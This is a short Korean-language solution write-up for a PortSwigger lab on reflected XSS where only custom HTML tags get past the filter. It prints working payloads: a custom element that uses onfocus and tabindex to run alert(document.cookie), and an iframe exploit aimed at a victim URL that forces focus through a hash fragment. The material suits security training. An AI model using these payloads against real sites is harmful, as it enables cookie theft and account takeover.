# 커스텀 태그 외 모든 태그가 차단된 HTML 컨텍스트의 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

커스텀 태그만 허용. 커스텀 요소 + 자동 포커스로 실행.

## 풀이

```
<xss id=x onfocus=alert(document.cookie) tabindex=1></xss>
```

iframe으로 전달하며 `#x`로 포커스:

```
<iframe src="https://VICTIM/?search=<xss id=x onfocus=print() tabindex=1></xss>#x" onload="this.src+='#x'"></iframe>
```

## 포인트

- 커스텀 태그 + `tabindex` + `onfocus` + hash(`#id`)로 포커스 유발.
